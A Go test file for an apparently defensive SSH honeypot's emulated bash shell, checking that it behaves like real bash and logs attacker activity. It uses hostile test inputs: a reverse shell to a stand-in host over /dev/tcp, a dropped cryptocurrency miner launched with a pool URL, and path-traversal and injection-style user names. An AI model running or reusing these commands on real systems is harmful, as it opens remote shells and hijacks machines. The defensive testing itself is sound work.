package shell_test

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"net/netip"
	"os"
	"path"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

// Each script's output and status are what bash 5.2 gives. Scripts of one test share a machine, but not files.
func TestScriptsRunAsBashRunsThem(t *testing.T) {
	h := newHost(t)
	for _, c := range []struct {
		src, out string
		status   int
	}{
		{`x=abcdef; echo ${x:1:2} ${x: -2} ${x#a} ${x##*c} ${x%f} ${x%%d*} ${x/c/X} ${x//[bc]/_} ${x^} ${#x} ${y:-n} ${y:=q} $y`,
			"bc ef bcdef def abcde abc abXdef a__def Abcdef 6 n q q\n", 0},
		{`a=(a b c); a[7]=z; unset 'a[1]'; echo "${a[@]}" ${#a[@]} "${!a[@]}" ${a[-1]}`, "a c z 3 0 2 7 z\n", 0},
		{`declare -A m=([a]=1); m["b c"]=2; echo ${#m[@]} "${m["b c"]}"`, "2 2\n", 0},
		{`echo $((712*177+50)) $((2**10)) $((0x1f)) $((010)) $((2#101)) $((5>3&&2>1)); i=5; echo $((i++)) $((++i)) $i`,
			"126074 1024 31 8 5 1\n5 7 7\n", 0},
		{`for ((i=0;i<3;i++)); do for j in a b; do [ $j = b ] && continue 2; echo $i$j; done; done`, "0a\n1a\n2a\n", 0},
		{`until [ "$x" = aaa ]; do x=a$x; done; while :; do break; done; echo $x`, "aaa\n", 0},
		{`case x in a|x) echo 1;;& *) echo 2;& z) echo 3;; *) echo 4;; esac`, "1\n2\n3\n", 0},
		{`f() { local x=1; g; echo $x $# $FUNCNAME; return 4; }; g() { x=2; }; x=0; f a b; echo $? $x`, "2 2 f\n4 0\n", 0},
		{`(echo a; exit 4); echo $?; { echo b; }; (x=1); echo "[$x]"; $(exit 7); echo $?`, "a\n4\nb\n[]\n7\n", 0},
		{`false | true | false; echo ${PIPESTATUS[@]} $?; set -o pipefail; false | true; echo $?`, "1 0 1 1\n1\n", 0},
		{`set -e; false || echo ok; if false; then :; fi; (exit 3); echo no`, "ok\n", 3},
		{`set -u; echo $nope; echo no`, "bash: line 1: nope: unbound variable\n", 127},
		{`trap 'echo bye $?' EXIT; exit 3`, "bye 3\n", 3},
		{`[[ abc =~ ^a(.)c$ ]] && echo ${BASH_REMATCH[1]}; [[ abc == a* && ! abc == "a*" ]] && echo glob`, "b\nglob\n", 0},
		{"cat <<EOF; cat <<'EOF'; cat <<-E; cat <<< \"$((1+1)) x\"\n$((1+2)) $(echo sub) \\$x\nEOF\n$x `y`\nEOF\n\tz\n\tE", "3 sub $x\n$x `y`\nz\n2 x\n", 0},
		{`echo a > f1; echo b >> f1; exec 3<f1; read x <&3; read y <&3; exec 3<&-; echo $y$x; echo both &> f2; cat f2`, "ba\nboth\n", 0},
		{`echo out 2>&1 >/dev/null; { echo c; echo d >&2; } 2>/dev/null; echo hi 1>&2 2>/dev/null`, "c\nhi\n", 0},
		{`cat <(echo 1) <(echo 2); echo x > >(cat)`, "1\n2\nx\n", 0},
		{`cat /proc/uptime 2 > /dev/null | (sleep 0.1; wc)`, "cat: 2: No such file or directory\n0\n", 0},
		{`IFS=: read -r a b <<< "x:y:z"; echo "$b"; read -n 2 z <<< abc; echo $z; echo 'a b' | { read q; echo "<$q>"; }`, "y:z\nab\n<a b>\n", 0},
		{`printf '%s-%03d\n' a 5 b 7; printf -v v %x 255; echo $v; echo -e "\x6F\x6B"; echo -ne '\x41\x00' | wc`, "a-005\nb-007\nff\nok\n0\n", 0},
		{`echo {a,b{1,2}}x {1..7..3} {c..a} '{x,y}' {}`, "ax b1x b2x 1 4 7 c b a {x,y} {}\n", 0},
		{`cd /usr/bin; cd ..; echo $PWD $OLDPWD ~ ~root ~nosuch; cd -; echo $?`, "/usr /usr/bin /root /root ~nosuch\n/usr/bin\n0\n", 0},
		{`set -- 'M 1' M2; echo "$#|$1|$2"; shift; echo "$*"; set -- -a -b v x; while getopts ab: o; do echo $o$OPTARG; done`, "2|M 1|M2\nM2\na\nbv\n", 0},
		{`sleep 0.01 & wait $!; echo $?; (exit 5) & wait $!; echo $?`, "0\n5\n", 0},
		{`(exit 6) & p=$!; sleep 0.2; wait -p who $p; echo $? $((who==p)); wait -n -p who; echo $? "<$who>"`, "6 1\n127 <>\n", 0},
		{`eval 'x=1; echo $x'; echo 'y=2; return 3' > s; . ./s; echo $? $y; . ./none`, "1\n3 2\nbash: line 1: ./none: No such file or directory\n", 1},
		{`foo; echo $?; /tmp; echo $?; ./none; echo $?; "" ; echo $?`,
			"bash: line 1: foo: command not found\n127\nbash: line 1: /tmp: Is a directory\n126\nbash: line 1: ./none: No such file or directory\n127\n" +
				"bash: line 1: : command not found\n127\n", 0},
		{`kill %1; cd /none; echo x > /none/y`, "bash: line 1: kill: %1: no such job\nbash: line 1: cd: /none: No such file or directory\n" +
			"bash: line 1: /none/y: No such file or directory\n", 1},
		{`/ip cloud print`, "bash: line 1: /ip: No such file or directory\n", 127},
		{`echo $((1/0)); echo no`, "bash: line 1: 1/0: division by 0 (error token is \"0\")\n", 1},
		{`set -x; echo "a b" $((3*4)); x=5`, "+ echo 'a b' 12\na b 12\n+ x=5\n", 0},
		{`echo ` + "`echo \"a b\"`" + `; echo $'a\tb\'' "\$x"`, "a b\na\tb' $x\n", 0},
		{`x='$(echo no)'; echo $x "*" ; echo /etc/pass?d /nope*`, "$(echo no) *\n/etc/passwd /nope*\n", 0},
		{"echo '\xff\xfe' | cat; x='\xc3'; echo ${#x}", "\xff\xfe\n1\n", 0},
		{`type cd; type -t if; command -v cat; hash -r; alias a=b; alias`, "cd is a shell builtin\nkeyword\n/usr/bin/cat\nalias a='b'\n", 0},
		{`mapfile -t l < <(printf '1\n2\n'); echo ${#l[@]}${l[1]}; umask; ulimit -c; echo $BASH_VERSION`, "22\n0022\n0\n5.2.21(1)-release\n", 0},
		{`exec cat /none; echo no`, "cat: /none: No such file or directory\n", 1},
		{`A=1 env | cat | while read l; do case $l in A=*) echo $l;; esac; done; echo "[$A]"`, "A=1\n[]\n", 0},
	} {
		h.want(c.src, c.out, c.status)
	}
}

func TestSyntaxErrorsAreWordedAsBashWordsThem(t *testing.T) {
	h := newHost(t)
	eof := "bash: -c: line 2: syntax error: unexpected end of file\n"
	near := func(tok, line string) string {
		return fmt.Sprintf("bash: -c: line 1: syntax error near unexpected token `%s'\nbash: -c: line 1: `%s'\n", tok, line)
	}
	for src, want := range map[string]string{
		"if true":                       eof,
		"for i in a; do":                eof,
		"{ echo a":                      eof,
		"echo 'abc":                     "bash: -c: line 1: unexpected EOF while looking for matching `''\n",
		"echo \"abc":                    "bash: -c: line 1: unexpected EOF while looking for matching `\"'\n",
		"echo $(ls":                     "bash: -c: line 2: unexpected EOF while looking for matching `)'\n",
		"echo a; )":                     near(")", "echo a; )"),
		"echo a;; echo b":               near(";;", "echo a;; echo b"),
		"if [[ ! -d /x ]]; then; a; fi": near(";", "if [[ ! -d /x ]]; then; a; fi"),
		"if true; then fi":              near("fi", "if true; then fi"),
		"cat <":                         near("newline", "cat <"),
		"echo a\nfi":                    "a\nbash: -c: line 2: syntax error near unexpected token `fi'\nbash: -c: line 2: `fi'\n",
	} {
		h.want(src, want, 2)
	}
}

func TestShIsDash(t *testing.T) {
	h := newHost(t)
	for _, c := range []struct {
		src, out string
		status   int
	}{
		{`foo; echo $0`, "sh: 1: foo: not found\nsh\n", 0},
		{`[[ a == a ]]; echo $?`, "sh: 1: [[: not found\n127\n", 0},
		{`echo {1..3} "$BASH_VERSION"; echo "a\tb"; echo -e x`, "{1..3} \na\tb\n-e x\n", 0},
		{`echo x; echo ${y:0:2}; echo no`, "x\nsh: 1: Bad substitution\n", 2},
		{`function f { :; }`, "sh: 1: Syntax error: \"}\" unexpected\n", 2},
		{`a=(1 2)`, "sh: 1: Syntax error: \"(\" unexpected\n", 2},
		{`if true; then echo`, "sh: 1: Syntax error: end of file unexpected (expecting \"fi\")\n", 2},
		{`echo "x`, "sh: 1: Syntax error: Unterminated quoted string\n", 2},
		{`cat <<< x`, "sh: 1: Syntax error: redirection unexpected\n", 2},
		{`cd /none; echo $?`, "sh: 1: cd: can't cd to /none\n2\n", 0},
		{`source x; exec /none`, "sh: 1: source: not found\nsh: 1: exec: /none: not found\n", 127},
	} {
		h.want("sh -c '"+strings.ReplaceAll(c.src, "'", `'\''`)+"'", c.out, c.status)
	}
	// The order of these two is not certain: &> is & and then >.
	if out, _ := h.run(`sh -c 'echo a &>/dev/null; echo b'`); !strings.Contains(out, "a\n") || !strings.Contains(out, "b\n") {
		t.Errorf("&> in dash: %q", out)
	}
}

func TestScriptsInFilesAndPipes(t *testing.T) {
	h := newHost(t)
	h.want("printf 'echo $0 $1 $#\\nfoo\\nfi\\n' > a.sh; bash a.sh x y; echo $?; sh a.sh",
		"a.sh x 2\na.sh: line 2: foo: command not found\na.sh: line 3: syntax error near unexpected token `fi'\na.sh: line 3: `fi'\n2\n"+
			"a.sh 0\na.sh: 2: foo: not found\na.sh: 3: Syntax error: \"fi\" unexpected\n", 2)
	h.want("./a.sh; chmod +x a.sh; ./a.sh q; printf '#!/bin/sh\\necho sh $1' > b; chmod +x b; ./b z; printf '#!/no/such\\n' > c; chmod +x c; ./c",
		"bash: line 1: ./a.sh: Permission denied\n./a.sh q 1\n./a.sh: line 2: foo: command not found\n./a.sh: line 3: syntax error near unexpected token `fi'\n"+
			"./a.sh: line 3: `fi'\nsh z\nbash: line 1: ./c: cannot execute: required file not found\n", 127)
	// A script on standard input shares it with the commands it runs.
	h.want("printf 'echo $x\\nread y\\ninput\\necho \"<$y>\"' | x=1 bash; bash none.sh", "1\n<input>\nbash: none.sh: No such file or directory\n", 127)
	h.want(`echo "echo \$((40+2))" | sh; echo exit 9 | bash -s; echo $?`, "42\n9\n", 0)

	scripts := h.events(shell.ScriptRun)
	if len(scripts) < 5 {
		t.Fatalf("%d scripts recorded", len(scripts))
	}
	found := false
	for _, e := range scripts {
		s, _ := e.Data["script"].(string)
		found = found || strings.Contains(s, `echo "<$y>"`) && e.SHA256 != "" && e.Data["from"] == "stdin"
	}
	if !found {
		t.Error("the piped script was not recorded whole")
	}
}

func TestEachLineIsRecordedOnceAsTyped(t *testing.T) {
	h := newHost(t)
	line := `cd /tmp && x=$(echo a | cat); false; echo "$x"`
	h.run(line)
	h.run("export HOME=/dev/null")
	o := h.options("root", io.Discard, io.Discard)
	seen := ""
	o.OnCommand = func(e *event.Event) bool { seen = e.Command; return false }
	shell.New(o).Run(t.Context(), "echo mine")
	ev := h.events(event.Command)
	if len(ev) != 2 || ev[0].Command != line || ev[1].Command != "export HOME=/dev/null" {
		t.Fatalf("recorded %+v", ev)
	}
	if d := ev[0].Data; d["status"] != 0 || d["cwd"] != "/root" || d["duration_ms"] == nil || ev[0].User != "root" {
		t.Errorf("data %v", d)
	}
	if seen != "echo mine" {
		t.Errorf("OnCommand saw %q", seen)
	}
}

func TestStateLastsForTheLoginAndFilesForTheSource(t *testing.T) {
	h := newHost(t)
	var out buffer
	s := shell.New(h.options("root", &out, &out))
	for _, l := range []string{"cd /tmp; x=5; f() { echo f$x; }", "f; pwd; exit 3", "echo $? still; echo keep > kept"} {
		s.Run(t.Context(), l)
	}
	if out.String() != "f5\n/tmp\n3 still\n" {
		t.Errorf("got %q", out.String())
	}
	h.want("cat /tmp/kept; echo $x", "keep\n\n", 0)
	h.src = "198.51.100.8:1234"
	h.want("cat /tmp/kept", "cat: /tmp/kept: No such file or directory\n", 1)
	h.src = "[2001:db8:1:2::5]:99"
	h.run("echo six > /tmp/kept")
	h.src = "[2001:db8:1:2:ffff::9]:98"
	h.want("cat /tmp/kept", "six\n", 0)
}

func TestAnyUserNameHasAHome(t *testing.T) {
	h := newHost(t)
	login := func(user, src string) string {
		var out buffer
		h.exec(user, src, "", &out, &out)
		return out.String()
	}
	first := login("postgres-admin", "echo $USER $HOME $UID; pwd; [ -f .bashrc ] && echo skel; echo x > /etc/passwd; echo mine > note")
	var uid int
	if _, err := fmt.Sscanf(first, "postgres-admin /home/postgres-admin %d\n/home/postgres-admin\n", &uid); err != nil || uid < 1001 ||
		!strings.HasSuffix(first, "skel\nbash: line 1: /etc/passwd: Permission denied\n") {
		t.Fatalf("first login: %q %v", first, err)
	}
	if again := login("postgres-admin", "echo $UID; cat note"); again != fmt.Sprintf("%d\nmine\n", uid) {
		t.Errorf("second login: %q", again)
	}
	u := shell.Account(h.deps, netip.MustParseAddr("198.51.100.7"), "postgres-admin")
	if u.UID != uid || strings.Join(u.Groups, ",") != "postgres-admin,sudo,docker" {
		t.Errorf("account %+v", u)
	}
	for _, name := range []string{"../../etc", "a:b\nroot:x", "", "-rf", strings.Repeat("a", 5000), "\xff\x00"} {
		if got := login(name, "pwd"); !strings.HasPrefix(got, "/") || strings.Count(got, "\n") != 1 || strings.Contains(got, "/..") {
			t.Errorf("user %.20q: %q", name, got)
		}
	}
}

func TestADroppedBinaryIsRecordedAndNeverRun(t *testing.T) {
	h := newHost(t)
	elf := func(machine byte) string {
		return fmt.Sprintf(`printf '\x7fELF\x02\x01\x01\0\0\0\0\0\0\0\0\0\x02\0\x%02x\0payload' > `, machine)
	}
	h.want(elf(0x3e)+"xmr; chmod +x xmr; ./xmr -o stratum+tcp://203.0.113.9:3333 -B; echo $?", "0\n", 0)
	h.want(elf(0xb7)+"arm; chmod +x arm; ./arm; echo $?; ./arm || echo next",
		"bash: line 1: ./arm: cannot execute binary file: Exec format error\n126\nbash: line 1: ./arm: cannot execute binary file: Exec format error\nnext\n", 0)
	s := shell.New(h.options("root", io.Discard, io.Discard))
	running := false
	for _, p := range s.Sys().Procs.List() {
		running = running || strings.HasPrefix(p.Args, "./xmr -o stratum")
	}
	if !running {
		t.Error("the miner is not in the process table of the next login")
	}
	ev := h.events(shell.MalwareRun)
	if len(ev) != 3 || len(ev[0].SHA256) != 64 || ev[0].File != "/root/xmr" || ev[0].Data["arch"] != "x86-64" || ev[1].Data["arch"] != "aarch64" {
		t.Fatalf("recorded %+v", ev)
	}
}

func TestCopiesOfRealProgramsStillWork(t *testing.T) {
	h := newHost(t)
	h.want("cat /usr/bin/whoami > /tmp/w; chmod +x /tmp/w; /tmp/w; PATH=/tmp:$PATH; w > /dev/null; /bin/whoami", "root\nroot\n", 0)
	h.want("echo 'echo mine' > /usr/bin/whoami; whoami", "mine\n", 0)
}

func TestDevTCPIsLoggedAndTimesOut(t *testing.T) {
	h := newHost(t)
	h.want(`exec 6<>/dev/tcp/203.0.113.5/60140 && echo -n 'GET /' >&6; echo after`,
		"bash: connect: No route to host\nbash: line 1: /dev/tcp/203.0.113.5/60140: No route to host\nafter\n", 0)
	h.want(`bash -i >& /dev/tcp/evil.example.com/4444 0>&1`, "bash: connect: No route to host\nbash: line 1: /dev/tcp/evil.example.com/4444: No route to host\n", 1)
	ev := h.events(event.Forward)
	if len(ev) != 2 || !strings.Contains(fmt.Sprint(ev[0]), "60140") || !strings.Contains(fmt.Sprint(ev[1]), "evil.example.com") {
		t.Fatalf("recorded %+v", ev)
	}
}

// Nothing in the shell may see the machine the honeypot runs on.
func TestTheHostIsOutOfReach(t *testing.T) {
	h := newHost(t)
	wd, _ := os.Getwd()
	name := path.Base(os.Getenv("HOME"))
	t.Setenv("HONEYPOT_SECRET", "leak")
	h.want("echo "+wd+"/*.go; echo ~"+name+"; cat "+wd+"/shell.go; echo $HONEYPOT_SECRET; . "+wd+"/shell.go",
		wd+"/*.go\n~"+name+"\ncat: "+wd+"/shell.go: No such file or directory\n\nbash: line 1: "+wd+"/shell.go: No such file or directory\n", 1)
}

func TestAttackersCommands(t *testing.T) {
	b, err := os.ReadFile("testdata/attackers.txt")
	if err != nil {
		t.Fatal(err)
	}
	lines := strings.Split(strings.TrimSpace(string(b)), "\n")
	if len(lines) < 80 {
		t.Fatalf("only %d commands", len(lines))
	}
	h := newHost(t)
	for _, l := range lines {
		out, st := h.run(l)
		if strings.Contains(out, "syntax error") || strings.Contains(out, "Segmentation") || strings.Contains(out, "Killed") || st == 2 || st == 139 {
			t.Errorf("%s\nstatus %d, output %q", l, st, out)
		}
	}
	if ev := h.events(event.Internal); len(ev) > 0 {
		t.Errorf("panic: %+v", ev[0])
	}
	if n := len(h.mem.Events(event.Command)); n != len(lines) {
		t.Errorf("%d commands recorded of %d", n, len(lines))
	}
}

func TestInputWithoutATerminal(t *testing.T) {
	h := newHost(t)
	var out buffer
	o := h.options("root", &out, &out)
	o.Stdin = strings.NewReader("echo $-\nfor i in 1 2\ndo echo $i\ndone\ncat\nfoo\n")
	if st := shell.New(o).Interactive(t.Context()); st != 0 {
		t.Errorf("status %d", st)
	}
	if got := out.String(); !strings.HasSuffix(got, "s\n1\n2\nfoo\n") || strings.Contains(got, "\r") || strings.Contains(got, "#") {
		t.Errorf("got %q", got)
	}
	ev := h.events(event.Command)
	if len(ev) != 3 || ev[1].Command != "for i in 1 2\ndo echo $i\ndone" {
		t.Errorf("recorded %+v", ev)
	}
}

// Commands use these to run others. In their own tests they have no shell.
func TestHelpersWithoutAShell(t *testing.T) {
	h := newHost(t)
	var out buffer
	sys := shell.New(h.options("root", io.Discard, io.Discard)).Sys()
	p := &shell.Proc{Sys: sys, Name: "xargs", Dir: "/tmp", Stdin: strings.NewReader("line one\nrest"), Stdout: &out, Stderr: &out}
	ctx := t.Context()
	if st := p.Exec(ctx, "echo", "a b"); st != 0 {
		t.Error("echo", st)
	}
	if st := p.Exec(ctx, "nosuch"); st != 127 {
		t.Error("nosuch", st)
	}
	if st := p.With("X=1").Script(ctx, `echo "$X $1"; pwd; exit 6`, "arg"); st != 6 {
		t.Error("script", st)
	}
	if l, err := p.ReadLine(); l != "line one" || err != nil {
		t.Error("ReadLine", l, err)
	}
	u := p.Account("eve")
	p.As(u).Exec(ctx, "whoami")
	p.Exec(ctx, "cat")
	if got := out.String(); got != "a b\nxargs: nosuch: No such file or directory\n1 arg\n/tmp\neve\nrest" {
		t.Errorf("got %q", got)
	}
	if !p.Has("cat") || p.Has("nosuch") || p.Find("cat") != "/usr/bin/cat" || p.IsTTY(0) {
		t.Error("Has, Find or IsTTY")
	}
	p.Terminal(true, false)()
	if _, ok := p.LookupUser("nobody-here"); ok {
		t.Error("LookupUser made one up")
	}
	start := time.Now()
	short, cancel := context.WithTimeout(ctx, 20*time.Millisecond)
	defer cancel()
	if p.Sleep(short, time.Hour) || time.Since(start) > raced.Limit(5*time.Second) {
		t.Error("Sleep ignored its context")
	}
	bare := &shell.Proc{Sys: sys}
	bare.Exec(ctx, "cat")
	bare.Exec(ctx, "sh", "-c", "echo x; cat")
}

func TestSudoKeepsTheBudgetAndChangesTheUser(t *testing.T) {
	h := newHost(t)
	var out buffer
	h.exec("ubuntu", `whoami; echo pw | sudo -S sh -c 'whoami; echo $HOME; echo r > /root/f'; cat /root/f; sudo cat /root/f; sudo nosuch`, "", &out, &out)
	if out.String() != "ubuntu\nroot\n/root\ncat: /root/f: No such file or directory\nr\nsudo: nosuch: command not found\n" {
		t.Errorf("got %q", out.String())
	}
}

func TestOutputToTwoWriters(t *testing.T) {
	h := newHost(t)
	var out, errs bytes.Buffer
	h.exec("root", "echo a; echo b >&2; cat", "from the client", &out, &errs)
	if out.String() != "a\nfrom the client" || errs.String() != "b\n" {
		t.Errorf("%q %q", out.String(), errs.String())
	}
}

func TestACommandThatPanicsOnlyCrashesItself(t *testing.T) {
	h := newHost(t)
	h.want("crash-test; echo $?", "Segmentation fault (core dumped)\n139\n", 0)
	if len(h.events(event.Internal)) != 1 {
		t.Error("the panic was not logged")
	}
}

// An alias in $( ) is read in the middle of a word.
func TestAliasInsideASubstitution(t *testing.T) {
	newHost(t).want("shopt -s expand_aliases\nalias l='echo -n'\nalias e='echo '\nalias x=y\necho 0123456789$(l)a\"$(l b; e x)\"c$(l d)$(e x)", "0123456789abycdy\n", 0)
}
